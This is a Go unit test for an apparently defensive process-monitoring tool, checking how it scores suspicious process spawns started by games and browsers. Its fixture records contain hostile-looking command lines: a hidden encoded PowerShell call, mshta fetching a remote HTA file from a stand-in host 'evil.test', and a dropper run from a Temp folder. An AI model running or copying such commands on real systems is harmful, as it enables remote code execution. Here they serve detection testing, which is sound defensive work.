package rules

import (
	"strings"
	"testing"

	"netvigil/internal/intel"
	"netvigil/internal/score"
)

func TestSuspiciousParentChildSpawns(t *testing.T) {
	db := &intel.Database{}

	// 1. Game -> powershell.exe -enc ... (High risk, score >= 85, zero sockets!)
	procs := []Process{
		{PID: 100, PPID: 1, Name: "steam.exe", ExePath: `C:\Program Files (x86)\Steam\steam.exe`, Signed: true},
		{PID: 200, PPID: 100, Name: "SpaceEngineers.exe", ExePath: `D:\SteamLibrary\steamapps\common\SpaceEngineers\Bin64\SpaceEngineers.exe`, Signed: true},
		{PID: 300, PPID: 200, Name: "powershell.exe", ExePath: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, CmdLine: "powershell.exe -w hidden -enc SQBFAFgA", Signed: true, Meta: score.BinaryMeta{SignatureStatus: "Valid", Publisher: "Microsoft Windows"}},
		// Benign same-folder helper & conhost.exe -> must NOT alert
		{PID: 301, PPID: 200, Name: "conhost.exe", ExePath: `C:\Windows\System32\conhost.exe`, Signed: true},
		{PID: 302, PPID: 200, Name: "DedicatedHelper.exe", ExePath: `D:\SteamLibrary\steamapps\common\SpaceEngineers\Bin64\DedicatedHelper.exe`, Signed: true},
		// Game -> Chrome with URL (Tier 2: 35-50, CmdLine visible)
		{PID: 303, PPID: 200, Name: "chrome.exe", ExePath: `C:\Program Files\Google\Chrome\Application\chrome.exe`, CmdLine: `"C:\Program Files\Google\Chrome\Application\chrome.exe" https://example.com/promo`, Signed: true, Meta: score.BinaryMeta{SignatureStatus: "Valid", Publisher: "Google LLC"}},
		// Game -> external app outside game folder (Tier 2: 35-50)
		{PID: 304, PPID: 200, Name: "SomeTool.exe", ExePath: `C:\Tools\SomeTool\SomeTool.exe`, Signed: true, Meta: score.BinaryMeta{SignatureStatus: "Valid", Publisher: "Acme"}},
		// Game -> unsigned binary in AppData\Local\Temp (Tier 1: >= 75)
		{PID: 305, PPID: 200, Name: "dropper.exe", ExePath: `C:\Users\[UserName]\AppData\Local\Temp\dropper.exe`, Signed: false, Meta: score.BinaryMeta{SignatureStatus: "NotSigned"}},
		// Browser -> cmd.exe and mshta.exe (Tier 1: >= 75)
		{PID: 400, PPID: 1, Name: "chrome.exe", ExePath: `C:\Program Files\Google\Chrome\Application\chrome.exe`, Signed: true},
		{PID: 401, PPID: 400, Name: "cmd.exe", ExePath: `C:\Windows\System32\cmd.exe`, CmdLine: "cmd.exe /c whoami", Signed: true},
		{PID: 402, PPID: 400, Name: "mshta.exe", ExePath: `C:\Windows\System32\mshta.exe`, CmdLine: "mshta.exe http://evil.test/a.hta", Signed: true},
	}

	// Zero sockets!
	findings := EvaluateLocal(procs, nil, nil, db)

	spawnByPID := map[int]score.Finding{}
	for _, f := range findings {
		if strings.HasPrefix(f.ID, "spawn-") {
			spawnByPID[f.Target.PID] = f
		}
	}

	// Steam -> SpaceEngineers.exe MUST NOT be flagged
	if f, bad := spawnByPID[200]; bad {
		t.Errorf("Steam -> game inside steamapps\\common should not alert, got: %+v", f)
	}
	// conhost.exe & same-folder helper MUST NOT be flagged
	if f, bad := spawnByPID[301]; bad {
		t.Errorf("Game -> conhost.exe should not alert, got: %+v", f)
	}
	if f, bad := spawnByPID[302]; bad {
		t.Errorf("Game -> same-folder helper should not alert, got: %+v", f)
	}

	// Game -> powershell -enc: High/Critical, score >= 85
	if f, ok := spawnByPID[300]; !ok || f.Score < 85 || f.Category != "process" || f.Provenance == nil || f.Provenance.IsVerifiedOS {
		t.Errorf("Game -> powershell -enc: bad finding %+v (ok=%v)", f, ok)
	}
	// Game -> chrome.exe with URL: Tier 2 (35..50), CmdLine has URL
	if f, ok := spawnByPID[303]; !ok || f.Score < 35 || f.Score > 50 || !strings.Contains(f.Target.CmdLine, "https://example.com/promo") {
		t.Errorf("Game -> chrome URL: bad finding %+v (ok=%v)", f, ok)
	}
	// Game -> external app outside install folder: Tier 2 (35..50)
	if f, ok := spawnByPID[304]; !ok || f.Score < 35 || f.Score > 50 {
		t.Errorf("Game -> external app: bad finding %+v (ok=%v)", f, ok)
	}
	// Game -> unsigned temp binary: Tier 1 (>= 75)
	if f, ok := spawnByPID[305]; !ok || f.Score < 75 || f.Provenance.Category != "unknown" {
		t.Errorf("Game -> unsigned temp binary: bad finding %+v (ok=%v)", f, ok)
	}
	// Browser -> cmd.exe and mshta.exe: Tier 1 (>= 75)
	for _, pid := range []int{401, 402} {
		if f, ok := spawnByPID[pid]; !ok || f.Score < 75 {
			t.Errorf("Browser -> PID %d: want score >= 75, got %+v (ok=%v)", pid, f, ok)
		}
	}
}
